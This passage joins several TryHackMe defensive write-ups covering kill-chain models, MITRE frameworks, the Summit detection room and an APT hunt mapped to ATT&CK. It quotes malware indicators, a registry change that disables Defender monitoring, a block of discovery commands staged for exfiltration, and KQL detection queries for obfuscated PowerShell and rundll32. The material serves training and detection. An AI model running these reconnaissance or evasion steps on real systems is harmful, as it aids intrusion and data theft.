| **2. Weaponization** | Bug / Malicious Code | **powershell** | Coupling malicious payloads with exploits (e.g., weaponizing PowerShell scripts or office macros). |
| **3. Delivery** | Sealed Package | **spearphishing attachment** | Transmitting the weaponized payload to the target (e.g., via targeted emails or infected USBs). |
| **4. Exploitation** | Target Laptop | **exploit public-facing application** | Triggering the malicious code by exploiting software vulnerabilities or web applicaton flaws. |
| **5. Installation** | Unpacked Box / Arrow | **dynamic linker hijacking** | Establishing persistence on the host system (e.g., dynamic link library hijacking, scheduled tasks, web shells). |
| **6. Command & Control** | Megaphone | **fallback channels** | Establishing a covert communication channel back to attacker infrastructure (e.g., C2 backup channels, DNS tunneling). |
| **7. Actions on Objectives** | Bullseye / Target | **data from local system** | Executing the primary goal (e.g., exfiltrating local host data, ransomware encryption, lateral movement). |

---

## 🔍 Practical Scenario Analysis

### 1. Kill Chain Lifecycle Framework
Understanding the intrusion lifecycle enables security teams to implement **Defense-in-Depth** controls at each layer, breaking the chain before adversaries reach their final objectives.

![Cyber Kill Chain Interactive Diagram]

<img width="674" height="647" alt="1 1" src="https://github.com/user-attachments/assets/6895d463-ad54-4306-84f4-ae2b46408a6c" />

---

### 2. Practical Attack Reconstruction
In the practical exercise, threat vectors were categorized across the 6 active scenario stages to trace the adversary path from weaponization through post-exploitation exfiltration:

* **Weaponization:** `powershell` — Payload created to execute malicious memory-resident scripts.
* **Delivery:** `spearphishing attachment` — Initial access vector used to deliver the payload directly to internal end-users.
* **Exploitation:** `exploit public-facing application` — Triggering unpatched application flaws on exposed network infrastructure.
* **Installation:** `dynamic linker hijacking` — Achieving system persistence by replacing legitimate shared libraries with malicious binaries.
* **Command & Control:** `fallback channels` — Maintaining robust operational control through redundant C2 communication channels.
* **Actions on Objectives:** `data from local system` — Harvesting and exfiltrating target host data.

![Cyber Kill Chain Scenario Mapping]

<img width="1365" height="646" alt="1 2" src="https://github.com/user-attachments/assets/ccbb72ca-2e51-4bff-9eb6-1f528bdee9a5" />

---

## 🎉 Room Completion

All tasks completed successfully on TryHackMe.

![TryHackMe Room Completed Screen]

<img width="1365" height="647" alt="3" src="https://github.com/user-attachments/assets/33bd6d7c-f9ae-4da2-98ab-4f954933f7d2" />




# TryHackMe: Unified Kill Chain — Room Writeup

A comprehensive guide and Security Operations Center (SOC) breakdown analyzing Paul Pols' **Unified Kill Chain (UKC)** framework, attack phase mapping, and practical threat scenario alignment on TryHackMe.

---

## 📌 Room Overview
* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Room:** Unified Kill Chain
* **Category:** Cyber Threat Intelligence (CTI) / Security Operations
* **Skills Tested:** Unified Kill Chain Mapping, Threat Modeling, TTP Identification, Adversary Lifecycle Analysis

---

## 🧭 Unified Kill Chain (UKC) Framework Overview

The Unified Kill Chain unifies the **Lockheed Martin Cyber Kill Chain** and **MITRE ATT&CK** into an 18-stage framework categorized under three primary tactical goals:

```text
       ┌─────────────────────────────────────────────────────────┐
       │                 THE UNIFIED KILL CHAIN                  │
       └────────────────────────────┬────────────────────────────┘
                                    │
         ┌──────────────────────────┼──────────────────────────┐
         ▼                          ▼                          ▼
   ┌───────────┐             ┌─────────────┐            ┌─────────────┐
   │  GOAL 1:  │             │   GOAL 2:   │            │   GOAL 3:   │
   │    IN     │ ──────────► │   THROUGH   │ ─────────► │     OUT     │
   │ (Initial  │             │  (Network   │            │ (Action on  │
   │ Foothold) │             │Propagation) │            │ Objectives) │
   └───────────┘             └─────────────┘            └─────────────┘
```

| UKC Goal Category | Focus Area | Key Tactical Phases Included |
| :--- | :--- | :--- |
| **Goal 1: In** | Initial Access & Foothold | Reconnaissance, Weaponization, Delivery, Social Engineering, Exploitation, Persistence |
| **Goal 2: Through** | Network Propagation & Escalation | Defense Evasion, Command & Control (C2), Pivoting, Privilege Escalation, Lateral Movement |
| **Goal 3: Out** | Action on Objectives | Target Identification, Exfiltration, Data Encrypting, Impact / Monetization |

---

## 🔍 Practical Phase Scenario Matching

During the practical assessment, adversary actions were evaluated and mapped to their corresponding phase within the Unified Kill Chain:

| Scenario Action Description | Correct UKC Phase | UKC Goal Category | Key Defensive Verification |
| :--- | :--- | :--- | :--- |
| **"The Attacker uses tools to gather information about a system"** | **Reconnaissance** | Goal 1: In | Active/Passive scanning and OSINT gathering prior to initial delivery. |
| **"The Attacker installs a malicious script to allow them remote access at a later date"** | **Persistence** | Goal 1: In | Maintaining host presence across system reboots and credential changes. |
| **"The hacked machine is being controlled from an Attacker's own server"** | **Command and Control** | Goal 2: Through | Establishing active beaconing channels back to C2 infrastructure. |
| **"The Attacker uses the hacked machine to access other servers on the same network"** | **Pivoting** | Goal 2: Through | Leveraging an internal compromised host to traverse network segments. |
| **"The Attacker steals a database and sells this to a 3rd party"** | **Action and Objectives** | Goal 3: Out | Fulfilling ultimate operational goals (Exfiltration, Impact, and Monetization). |

---

## 📸 Lab Screenshots & Verification

### 1. Phase Mapping Scenarios

![Reconnaissance Phase Mapping]<img width="665" height="645" alt="1 1" src="https://github.com/user-attachments/assets/49b42f71-6fac-4bc1-a19d-02cb2800de65" />
![Persistence Phase Mapping]<img width="668" height="646" alt="1 2" src="https://github.com/user-attachments/assets/1a54cd8e-2c2f-4f58-90bd-89a7e6d6470b" />
![Command and Control Phase Mapping]<img width="666" height="644" alt="1 3" src="https://github.com/user-attachments/assets/b172e6e3-3e22-4914-8ec4-baae7dc8e528" />
![Pivoting Phase Mapping]<img width="665" height="645" alt="1 4" src="https://github.com/user-attachments/assets/6fcb6c3c-8adb-483c-9fef-bcac932f81f7" />
![Action on Objectives Phase Mapping]<img width="668" height="645" alt="1 5" src="https://github.com/user-attachments/assets/108b8925-1d8e-4018-9194-91a6e353df93" />

---

### 2. Task Progress & Room Completion

All 9 tasks completed successfully on TryHackMe.

![TryHackMe Task Completion List]<img width="1365" height="606" alt="1 6" src="https://github.com/user-attachments/assets/efcf89e1-a80d-46c4-889b-56c031a4e7fd" />
![TryHackMe Room Completed Screen]<img width="1365" height="647" alt="2" src="https://github.com/user-attachments/assets/25e6ad68-c703-477c-b9ee-7e941f32c95a" />




# TryHackMe: MITRE — Room Writeup

A comprehensive walkthrough and Security Operations Center (SOC) breakdown analyzing the **MITRE** room on TryHackMe, covering threat actor profiling, analytics repositories, defensive countermeasure matrices, and emerging technology frameworks.

---

## 📌 Room Overview
* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Room:** MITRE
* **Category:** Cyber Threat Intelligence (CTI) / Threat Hunting / Defensive Engineering
* **User:** kaviboy
* **Tasks Completed:** 8 / 8
* **Skills Tested:** Threat Actor Profiling (ATT&CK), Operational Detection Rules (CAR), Countermeasure Mapping (D3FEND), Emerging Domain Security (AADAPT & ATLAS).

---

## 🧭 Key Frameworks & Knowledge Domains

### 1. MITRE ATT&CK® Framework & Threat Intelligence
* **Adversary Profiling:** Evaluated threat actor profiles such as **Mustang Panda (G0129)**, analyzing associated aliases (TA416, RedDelta, BRONZE PRESIDENT, STALEY TAURUS, etc.) and targeted industries across diplomatic, non-governmental, and research entities.
* **ATT&CK Navigator:** Utilized ATT&CK Navigator layers to visualize attack paths spanning Reconnaissance, Initial Access (*Spearphishing Link/Attachment*), Execution (*PowerShell, Command Interpreter*), and Persistence (*Registry Run Keys / Autostart*).

### 2. MITRE Cyber Analytics Repository (CAR)
* Examined detection-focused analytics designed to identify specific adversary TTPs in host telemetry.
* **Featured Analytic:** `CAR-2020-09-001: Scheduled Task - FileAccess` — detection mechanism for Windows Task Scheduler persistence and execution via creation/modification of files in `C:\Windows\Tasks` or `C:\Windows\System32\Tasks`.

### 3. MITRE D3FEND™ Framework
* Navigated the defensive countermeasure knowledge graph to align defensive capabilities against offensive ATT&CK techniques.
* **Featured Countermeasure:** `D3-UBA (User Behavior Analysis)` — leveraging statistical algorithms and anomaly detection to identify malicious insider behavior and unexpected activity patterns.

### 4. Specialized & Emerging MITRE Frameworks
* **MITRE AADAPT™:** Evaluated specialized threat vectors targeting modern technology stacks (`ADT3025: Scrape Blockchain Data` under Collection tactic).
* **MITRE ATLAS™:** Analyzed threat intelligence matrices for Artificial Intelligence and Machine Learning assets (`AML.T0068: LLM Prompt Obfuscation` under Defense Evasion).

---

## 🔍 Practical Lab Breakdown

| Task | Topic | Key Focus & Reference Material |
| :--- | :--- | :--- |
| **Task 1** | Introduction | Overview of MITRE ecosystem resources |
| **Task 2** | ATT&CK® Framework | Tactics, Techniques, Sub-techniques, and Matrices |
| **Task 3** | ATT&CK in Operation | Real-world threat scenario mapping & ATT&CK Navigator |
| **Task 4** | ATT&CK for Threat Intelligence | Threat Actor profiling (Mustang Panda / G0129) |
| **Task 5** | Cyber Analytics Repository (CAR) | Threat detection rules & analytic coverage (`CAR-2020-09-001`) |
| **Task 6** | MITRE D3FEND Framework | Countermeasure Knowledge Graph (`D3-UBA`) |
| **Task 7** | Other MITRE Projects | Emerging matrices: MITRE AADAPT (`ADT3025`) & MITRE ATLAS (`AML.T0068`) |
| **Task 8** | Conclusion | Practical summary and learning path integration |

---

## 📸 Lab Evidence & Verification

### Threat Intelligence & ATT&CK Mapping
![Mustang Panda Profile]<img width="1365" height="646" alt="1 1" src="https://github.com/user-attachments/assets/7379dcf2-9669-4d03-a1a4-a3bcbcaed7f5" />
![ATT&CK Navigator Layer]<img width="1365" height="645" alt="1 2" src="https://github.com/user-attachments/assets/2e615a74-228c-4090-9cab-172747d28aaf" />
![MITRE ATT&CK Groups]<img width="1365" height="646" alt="1 3" src="https://github.com/user-attachments/assets/1151c3e6-2d39-46e2-b3f7-c76ad05a3df1" />
### Cyber Analytics & Defensive Countermeasures
![CAR Scheduled Task Analytic]<img width="1365" height="647" alt="1 4" src="https://github.com/user-attachments/assets/5c522c60-d854-4cf2-a788-9a8d1ed3bd6f" />
![D3FEND User Behavior Analysis]<img width="1365" height="646" alt="1 5" src="https://github.com/user-attachments/assets/e014736f-a8ba-44e0-ba5a-18c79341b840" />

![D3FEND Countermeasure Matrix]
### Specialized & Emerging Frameworks
![MITRE AADAPT Blockchain Scraping]<img width="1365" height="645" alt="1 7" src="https://github.com/user-attachments/assets/c643d0b7-1c6e-4624-ab72-7e385f2b92ea" />
![MITRE ATLAS LLM Prompt Obfuscation]<img width="1365" height="646" alt="1 8" src="https://github.com/user-attachments/assets/26c1ec5c-0945-4a67-84af-33c87b72ffff" />

### Room Progress & Completion
![TryHackMe Task List]<img width="1365" height="646" alt="2" src="https://github.com/user-attachments/assets/c68eae00-58b3-4c01-b2ba-7b57ac8ca057" />
![TryHackMe Room Completed]<img width="1365" height="647" alt="3" src="https://github.com/user-attachments/assets/2ce0003b-25c2-4219-aa79-2de37133b67c" />





# TryHackMe: Summit — Complete Writeup & Defense Guide

## 📌 Room Metadata
* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Room Name:** Summit
* **Category:** Defensive Security / Threat Hunting / Detection Engineering
* **User:** kaviboy
* **Completion Status:** 100% Complete

---


## 📐 Detection Matrix & Pyramid Mapping

| Tier | Level | Sample Binary | Extracted Artifact / Behavioral Pattern | Defensive Action / Rule Applied | MITRE ATT&CK ID |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **Hash Values** | 1 | `sample1.exe` | `9c550591a25c6228cb7d74d970d133d75c961ffed2ef7180144859cc09efca8c` | Added SHA256 to EDR Blocklist | N/A |
| **IP Addresses** | 2 | `sample2.exe` | Destination IP: `154.35.10.113:4444` | Firewall Egress Deny Rule | N/A |
| **Domain Names** | 3 | `sample3.exe` | Domain: `emudyn.bresonicz.info` | DNS Filtering Deny Rule | N/A |
| **Host Artifacts** | 4 | `sample4.exe` | Key: `...\Real-Time Protection`<br>Name: `DisableRealtimeMonitoring`<br>Value: `1` | Sysmon Registry Modification Rule | Defense Evasion (TA0005) |
| **Tools** | 5 | `sample5.exe` | Remote IP/Port: `any`<br>Payload Size: `97 bytes`<br>Frequency: `1800 seconds` | Sysmon Network Connection Rule | Command & Control (TA0011) |
| **TTPs** | 6 | `sample6.exe` | Path: `%temp%`<br>File Name: `exfiltr8.log` | Sysmon File Creation & Modification Rule | Collection (TA0009) |

---

## 🔍 Level-by-Level Walkthrough

### 🚨 Level 1: Hash Values (Trivial)

#### 1. Analysis & Artifact Extraction
Submitted `sample1.exe` to PicoSecure Malware Sandbox. Identified static file hash matching Metasploit payload signature:
* **SHA256:** `9c550591a25c6228cb7d74d970d133d75c961ffed2ef7180144859cc09efca8c`

![Level 1 Sandbox Analysis]<img width="1365" height="646" alt="1 1" src="https://github.com/user-attachments/assets/83e4c62f-e04f-4249-a642-8530e7345bcb" />

#### 2. EDR Rule Configuration
Added the SHA256 string directly into the EDR Hash Blocklist engine to prevent binary execution across endpoints.

![Level 1 Hash Block Rule]<img width="1365" height="644" alt="1 2" src="https://github.com/user-attachments/assets/14ba1d9d-4f3e-4069-924c-7752a5b57cf4" />

#### 3. Adversary Reaction
Sphinx acknowledged the block but noted that recompiling or re-packing source code alters hash values instantaneously.

![Level 1 Email Response]<img width="1365" height="494" alt="1 3" src="https://github.com/user-attachments/assets/f26f8526-5cbe-4a4e-8521-7e0451da18f2" />

---

### 🌐 Level 2: IP Addresses (Easy)

#### 1. Analysis & Artifact Extraction
Inspected process network activity for `sample2.exe` (`PID: 1927`). Captured direct socket connections over non-standard C2 port `4444`:
* **Target C2 IP:** `154.35.10.113`

![Level 2 Network Log Analysis]<img width="1365" height="645" alt="2 1" src="https://github.com/user-attachments/assets/95b8c179-1504-4671-88d7-41eb3ccf7f11" />

#### 2. Firewall Rule Configuration
Configured an Egress rule in Firewall Rule Manager targeting the command-and-control server IP:
* **Rule Type:** Egress
* **Destination IP:** `154.35.10.113`
* **Action:** Deny

![Level 2 Firewall Deny Rule]<img width="1365" height="646" alt="2 2" src="https://github.com/user-attachments/assets/e1cd0a00-a22d-441d-b211-2fd53826117f" />

#### 3. Adversary Reaction
Sphinx stated that IP blocklists create minor inconvenience, as adversaries can migrate infrastructure to new hosting providers quickly.

![Level 2 Email Response]<img width="1365" height="538" alt="2 3" src="https://github.com/user-attachments/assets/0ad5bf47-6ba0-4186-a899-2263b3752c5f" />

---

### 🏷️ Level 3: Domain Names (Simple)

#### 1. Analysis & Artifact Extraction
Analyzed fallback DNS queries triggered by `sample3.exe` attempting to resolve C2 domain infrastructure:
* **Malicious Domain:** `emudyn.bresonicz.info`

![Level 3 DNS Logs]<img width="1365" height="646" alt="3 1" src="https://github.com/user-attachments/assets/a0a7488d-75ce-4847-ad75-68c139dcbdb4" />

#### 2. DNS Rule Configuration
Added a deny rule in DNS Rule Manager under the Malware category:
* **Domain Name:** `emudyn.bresonicz.info`
* **Category:** Malware
* **Action:** Deny

![Level 3 DNS Block Rule]<img width="1364" height="647" alt="3 2" src="https://github.com/user-attachments/assets/3598273c-611c-4f5d-9849-10a54f85c63e" />

#### 3. Adversary Reaction
Sphinx noted that revoking domain infrastructure increases financial overhead and forces waiting times for DNS propagation.

![Level 3 Email Response]<img width="1363" height="530" alt="3 3" src="https://github.com/user-attachments/assets/988205da-7e30-4990-8349-b6d321d15715" />

---

### 💻 Level 4: Host Artifacts (Annoying)

#### 1. Analysis & Artifact Extraction
Reviewed host system activity for `sample4.exe`. Captured registry manipulation aiming to neutralize local Windows Defender real-time protection:
* **Registry Key:** `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection`
* **Registry Name:** `DisableRealtimeMonitoring`
* **Value:** `1`

![Level 4 Registry Log Analysis]<img width="1365" height="646" alt="4 1" src="https://github.com/user-attachments/assets/ccdd76f4-2b8f-4841-87df-cdebcef0b023" />

#### 2. Sysmon Detection Rule
Configured a host-based Sysmon Registry Modification detection rule mapped to **MITRE ATT&CK Defense Evasion (TA0005)**:
* **Registry Key:** `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection`
* **Registry Name:** `DisableRealtimeMonitoring`
* **Value:** `1`
* **ATT&CK ID:** `Defense Evasion (TA0005)`

![Level 4 Sysmon Registry Rule]<img width="1365" height="645" alt="4 2" src="https://github.com/user-attachments/assets/95db43a3-ebef-45ed-9a68-0d71eaf65e55" />

#### 3. Adversary Reaction
Sphinx acknowledged that host artifact detection destroyed local execution scripts, forcing them to re-architect back-end communication frameworks.

![Level 4 Email Response]<img width="1365" height="647" alt="4 3" src="https://github.com/user-attachments/assets/c1825d0a-4ead-4ef5-b423-b448b6da0b57" />

---

### 🛠️ Level 5: Tools & Network Artifacts (Challenging)

#### 1. Analysis & Artifact Extraction
Evaluated `outgoing_connections.log` attached to `sample5.exe`. Identified automated C2 SSL beaconing behavior executing consistently every 30 minutes (1800s) carrying a uniform 97-byte payload:
* **Payload Size:** `97 bytes`
* **Beacon Frequency:** `1800 seconds`

![Level 5 Connection Log Analysis]<img width="1365" height="647" alt="5 1" src="https://github.com/user-attachments/assets/ae636fad-711f-4df6-92c9-585318f2bf24" />

#### 2. Sysmon Detection Rule
Configured a Sysmon Network Connection rule targeting beacon behavior mapped to **MITRE ATT&CK Command and Control (TA0011)**:
* **Remote IP:** `any`
* **Remote Port:** `any`
* **Size (bytes):** `97`
* **Frequency (seconds):** `1800`
* **ATT&CK ID:** `Command and Control (TA0011)`

![Level 5 Sysmon Network Rule]<img width="1365" height="644" alt="5 2" src="https://github.com/user-attachments/assets/6345bf2e-c23c-4d47-92a2-73de25bf31f2" />

#### 3. Adversary Reaction
Sphinx reported that detecting tool behaviors invalidated their entire framework, forcing significant financial and retraining investment.

![Level 5 Email Response]<img width="1365" height="644" alt="5 3" src="https://github.com/user-attachments/assets/865900da-050e-438d-9455-1c63e10328f8" />

---

### 🥷 Level 6: TTPs — Tactics, Techniques & Procedures (Tough)

#### 1. Command Log & Behavioral Analysis
Reviewed `commands.log` for `sample6.exe`. Identified automated discovery and exfiltration staging scripts executing local commands and piping system data to `%temp%\exfiltr8.log`:

```cmd
dir c:\ >> %temp%\exfiltr8.log
dir "c:\Documents and Settings" >> %temp%\exfiltr8.log
dir "c:\Program Files\" >> %temp%\exfiltr8.log
dir d:\ >> %temp%\exfiltr8.log
net localgroup administrator >> %temp%\exfiltr8.log
ver >> %temp%\exfiltr8.log
systeminfo >> %temp%\exfiltr8.log
ipconfig /all >> %temp%\exfiltr8.log
netstat -ano >> %temp%\exfiltr8.log
net start >> %temp%\exfiltr8.log
```

![Level 6 Exfiltration Commands]<img width="1365" height="646" alt="6 1" src="https://github.com/user-attachments/assets/2da5eb92-9d2e-48a9-a83a-44332f868253" />

#### 2. Sysmon Detection Rule
Created a Sysmon File Creation and Modification detection rule targeting the exfiltration staging artifact mapped to **MITRE ATT&CK Collection (TA0009)**:
* **File Path:** `%temp%`
* **File Name:** `exfiltr8.log`
* **ATT&CK ID:** `Collection (TA0009)`

![Level 6 Sysmon File Rule]<img width="1365" height="645" alt="6 2" src="https://github.com/user-attachments/assets/cc2f6318-2b38-4e46-ade4-bb326182e3c5" />

#### 3. Adversary Surrender & Final Verification
Detecting behavioral TTPs placed defense at the apex of the Pyramid of Pain. Sphinx officially surrendered, stating that changing core operational habits requires too much research and retraining.

![Level 6 Surrender Email]<img width="1364" height="490" alt="6 3" src="https://github.com/user-attachments/assets/a62e3c2c-4ebf-469d-b929-60bb6dd73934" />

![Final Inbox Status]

<img width="451" height="645" alt="8" src="https://github.com/user-attachments/assets/61ffa863-a0bb-428c-ba39-f183907f258f" />

---

## 🏆 Room Completion Banner

![TryHackMe Room Complete]<img width="1365" height="646" alt="7" src="https://github.com/user-attachments/assets/2b3ac6e7-f73a-4f26-a76c-5b643ca44858" />




# 🛡️ Threat Hunting & Incident Response Report: E-Corp APT Investigation

![MITRE ATT&CK](https://img.shields.io/badge/Framework-MITRE%20ATT%26CK-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Threat%20Neutralized-success?style=for-the-badge)
![Domain](https://img.shields.io/badge/Domain-SOC%20%2F%20Threat%20Hunting-red?style=for-the-badge)

---

## 📌 Investigation Overview

| Metric | Details |
| :--- | :--- |
| **Target Organization** | E-Corp Enterprise Infrastructure |
| **Threat Actor** | Advanced Persistent Threat (APT) |
| **Primary Objective** | Exfiltration of Intellectual Property (SharePoint) |
| **Attack Vector** | Phishing E-mail with Malicious Attachment |
| **Final Outcome** | 🛑 **Intercepted & Neutralized** (Data Exfiltration Blocked) |

---

## 📋 Executive Summary

> **CRITICAL INCIDENT SUMMARY**  
> SOC analysts identified and neutralized a sophisticated intrusion campaign targeting E-Corp's core information repositories. Proactive threat hunting verified that while the adversary achieved internal foothold and credential movement, containment controls successfully prevented the egress of sensitive intellectual property.

The threat lifecycle progressed across the following operational phases:
* 🎯 **Initial Access:** Delivered via spearphishing emails containing malicious attachments.
* ⚙️ **Execution & Persistence:** Built on native Windows scripting environments (`powershell.exe` & `cmd.exe`) and auto-run registry keys.
* 🥷 **Defense Evasion:** Executed via proxy binary execution utilizing `rundll32.exe`.
* 🔎 **Discovery & Lateral Movement:** Internal reconnaissance via `tcpdump` and lateral pivot through `SMB/Windows Admin Shares`.
* 📦 **Collection & C2 Egress:** Staging inside **SharePoint** with attempted egress over external and multi-hop proxy networks.

---

## 🛠️ Investigation Methodology

The investigation was aligned with the **MITRE ATT&CK Framework** to map observed adversary behaviors across endpoint event logs, registry modifications, process telemetry, and network traffic captures.

### 🗺️ Mapped ATT&CK Matrix Summary

| Tactic | Technique | MITRE ID | Artifact / Indicator |
| :--- | :--- | :--- | :--- |
| **Initial Access** | Spearphishing Attachment | `T1566.001` | Malicious email deliverable |
| **Execution** | Command and Scripting Interpreter | `T1059.001 / .003` | `powershell.exe` & `cmd.exe` |
| **Persistence** | Registry Run Keys / Startup Folder | `T1547.001` | Obfuscated startup registry entry |
| **Defense Evasion** | System Binary Proxy Execution | `T1218.011` | `rundll32.exe` execution |
| **Discovery** | Network Sniffing | `T1040` | `tcpdump` binary deployment |
| **Lateral Movement**| Remote Services | `T1021.002` | SMB / Windows Admin Shares (`C$`, `ADMIN$`) |
| **Collection** | Information Repositories | `T1213.002` | Unauthorized SharePoint access |
| **Command & Control**| Proxy | `T1090.002 / .003`| External & Multi-hop Proxy channels |

---

## 🔍 Detailed Incident Analysis

### 1. 🎯 Initial Access
The threat actor established entry into E-Corp's internal ecosystem using **Spearphishing Attachments** (`T1566.001`). The attached malicious file contained embedded delivery code designed to initiate secondary stager downloads upon user execution.

![ATT&CK Navigator - Initial Access - Spearphishing Attachment]<img width="1365" height="647" alt="1 1" src="https://github.com/user-attachments/assets/3a16c123-0473-41ba-90bd-d06a3f911f6f" />

![Initial Access Verification]<img width="1365" height="421" alt="1 2" src="https://github.com/user-attachments/assets/6fd64719-e3c5-4206-93ec-62fa2ecb6fc8" />

---

### 2. ⚙️ Execution
Following the initial trigger, the stager invoked native command-line shells to interpret obfuscated scripts. Analysis confirmed execution logs stemming from both **PowerShell** (`T1059.001`) and **Windows Command Shell** (`T1059.003`).

![ATT&CK Navigator - Command and Scripting Interpreters]<img width="1365" height="646" alt="1 3" src="https://github.com/user-attachments/assets/d677b135-b5f2-4070-8bf7-1e6ee51fa1ad" />

![Execution Verification]<img width="1365" height="520" alt="1 4" src="https://github.com/user-attachments/assets/d3eed98d-919b-4033-93d2-d522a1241edf" />

---

### 3. 🔄 Persistence
To ensure persistent access across system restarts, the script modified auto-start entry locations in the Windows Registry, targeting **Registry Run Keys** (`T1547.001`) to automatically execute the secondary payload upon user logon.

![ATT&CK Navigator - Registry Run Keys]<img width="1365" height="645" alt="1 5" src="https://github.com/user-attachments/assets/813ec611-a0c8-47c4-8f6b-7ae1dbc51585" />

![Persistence Verification]<img width="1365" height="434" alt="1 6" src="https://github.com/user-attachments/assets/e836b4ff-12ad-4d74-ac92-5308386297ee" />

---

### 4. 🥷 Defense Evasion
To bypass signature-based endpoint monitoring and security controls, the APT utilized Living-off-the-Land Binaries (LotBins). Specifically, **Rundll32** (`rundll32.exe` - `T1218.011`) was leveraged to proxy the execution of untrusted dynamic-link libraries (DLLs).

![ATT&CK Navigator - System Binary Proxy Execution (Rundll32)]<img width="1365" height="638" alt="1 7" src="https://github.com/user-attachments/assets/2fea7e1d-f477-47b9-9ffc-260b78becfff" />

![Defense Evasion Verification]<img width="1363" height="540" alt="1 8" src="https://github.com/user-attachments/assets/4b6c75db-eabb-441d-84c8-49752d8ad6b1" />

---

### 5. 🔎 Discovery
Once host persistence was secured, the adversary dropped the packet capture tool `tcpdump` on the host to perform internal **Network Sniffing** (`T1040`). This allowed the actor to analyze subnet traffic and locate high-value target assets.

![ATT&CK Navigator - Discovery / Network Sniffing]<img width="1365" height="644" alt="1 9" src="https://github.com/user-attachments/assets/8285815e-38c9-48e8-be28-9eef3c1bc65f" />

![Discovery Verification]<img width="1365" height="359" alt="1 10" src="https://github.com/user-attachments/assets/c7beff90-cee4-4cf2-a471-aaaef66bc5df" />

![ATT&CK Navigator Discovery Layer Details]<img width="1365" height="644" alt="1 11" src="https://github.com/user-attachments/assets/653ea262-a22f-4353-87ff-b92b55f64247" />

![Progress Check 1]<img width="1365" height="352" alt="1 12" src="https://github.com/user-attachments/assets/81b8bc3f-608a-4106-a74e-613ef9a09f4e" />

---

### 6. 🚀 Lateral Movement
Leveraging harvested network credentials, the APT traversed the corporate network via **SMB / Windows Admin Shares** (`T1021.002`) (e.g., `ADMIN$`, `C$`), enabling remote process execution across adjacent servers.

![ATT&CK Navigator - Remote Services / SMB Shares]<img width="1364" height="646" alt="1 13" src="https://github.com/user-attachments/assets/09c4e9e9-9b98-4b46-9f7b-fb2f200e9abd" />

![Lateral Movement Verification]<img width="1365" height="443" alt="1 14" src="https://github.com/user-attachments/assets/97d8ebbe-a43e-42f7-ac26-30056c9aa3eb" />

---

### 7. 📦 Collection
The adversary pivoted directly toward E-Corp's core intellectual property repository: **SharePoint** (`T1213.002`). Unauthorized queries and file access logs confirmed intent to stage sensitive enterprise files for exfiltration.

![ATT&CK Navigator - Information Repositories / Sharepoint]<img width="1365" height="647" alt="1 15" src="https://github.com/user-attachments/assets/1f2eb2c5-f22a-467e-a997-ad423ff7a81c" />

![Collection Verification]<img width="1365" height="392" alt="1 16" src="https://github.com/user-attachments/assets/7b136eb7-9d77-49f4-9175-3d168ebcdfe6" />

---

### 8. 🌐 Command & Control / Exfiltration
Due to outbound egress restrictions at E-Corp's perimeter, the APT attempted to establish C2 communication and exfiltration pipelines using **External Proxies** (`T1090.002`) and **Multi-hop Proxies** (`T1090.003`). Proactive blocking of these egress proxy nodes prevented any data transfer.

![ATT&CK Navigator - Proxy Infrastructure]<img width="1365" height="646" alt="1 17" src="https://github.com/user-attachments/assets/9ee12387-ef6c-4c9a-acfa-dd147f22e7e0" />

![Command & Control Verification]<img width="1365" height="495" alt="1 18" src="https://github.com/user-attachments/assets/34c9a349-b322-416d-940c-161db9bbf9ad" />

![Full ATT&CK Matrix Overview]<img width="1363" height="643" alt="1 19" src="https://github.com/user-attachments/assets/a6529b16-cf7d-48bd-b23e-9b81982979c0" />

![Final Task Verification]<img width="1365" height="625" alt="1 20" src="https://github.com/user-attachments/assets/5cf912a7-512d-4f5c-aa5e-e583790337fa" />

---

### 🏆 Mission Accomplished
![Room Completed Banner]<img width="1365" height="644" alt="1 21" src="https://github.com/user-attachments/assets/37b50c60-425f-4612-8d99-964d875ef435" />

---

## ⚡ Detection & SIEM Queries

Below are production-ready SIEM queries to detect these TTPs in an enterprise logging environment:

### 1. Obfuscated PowerShell Execution
```kql
process.name: "powershell.exe" AND process.args: ("-EncodedCommand" OR "-e " OR "-nop" OR "-w hidden" OR "-enc")
```

### 2. Registry Persistence (Run Key Addition)
```kql
event.code: "13" AND target.path: "*\\Software\\Microsoft\\Windows\\CurrentVersion\\Run*"
```

### 3. Suspicious Rundll32 Execution
```kql
process.name: "rundll32.exe" AND NOT (process.parent.name: "explorer.exe" OR process.parent.name: "svchost.exe")
```

### 4. Sniffing Utility Execution on Endpoints
```kql
process.name: ("tcpdump.exe" OR "tshark.exe" OR "windump.exe") AND NOT (user.name: "admin_*")
```

### 5. Administrative Share Access (SMB)
```kql
event.code: "5140" AND share.name: ("*\\ADMIN$" OR "*\\C$")
```

---

## 💡 Mitigation & Defensive Recommendations

> [!IMPORTANT]
> A multi-layered defense strategy combining host isolation, strict access controls, and network filtering is required to prevent similar APT campaigns.

### 🔴 Immediate Incident Remediation
* **Host Isolation:** Immediately isolate all endpoints exhibiting `tcpdump` execution or anomalous `rundll32.exe` parent-child activity.
* **Credential Invalidation:** Reset passwords and revoke active tokens for all Active Directory user accounts involved in the SMB and SharePoint sessions.
* **Perimeter Blocking:** Block all external IP addresses and multi-hop proxy domains associated with the C2 infrastructure at the firewall level.

### 🔵 Strategic Enterprise Hardening
* **Email Attachment Security:** Enforce strict attachment rules at the secure email gateway (SEG) to block container/script formats (`.iso`, `.vbs`, `.js`, `.xlsm`) and run automated sandbox checks.
* **Attack Surface Reduction (ASR):** Enable Windows ASR rules prohibiting Office applications from launching child processes.
* **PowerShell Hardening:** Force **Constrained Language Mode (CLM)** system-wide and enable **Script Block Logging (Event ID 4104)**.
* **Restrict Admin Shares:** Restrict SMB admin share connections using local Windows Firewall rules and enforce **Network Level Authentication (NLA)**.
* **Data Loss Prevention (DLP):** Implement granular DLP monitoring on SharePoint deployments and enforce conditional access policies for unmanaged devices.




<div align="center">

# 🎣 TryHackMe: Phishing Emails 1

[![TryHackMe](https://img.shields.io/badge/TryHackMe-Phishing%20Emails%201-red?style=for-the-badge&logo=tryhackme)](https://tryhackme.com)
[![Role](https://img.shields.io/badge/Role-SOC%20Analyst%20Level%201-blue?style=for-the-badge&logo=shield)](https://tryhackme.com)
[![Status](https://img.shields.io/badge/Status-Completed%20100%25-brightgreen?style=for-the-badge&logo=checkmark)](https://tryhackme.com)
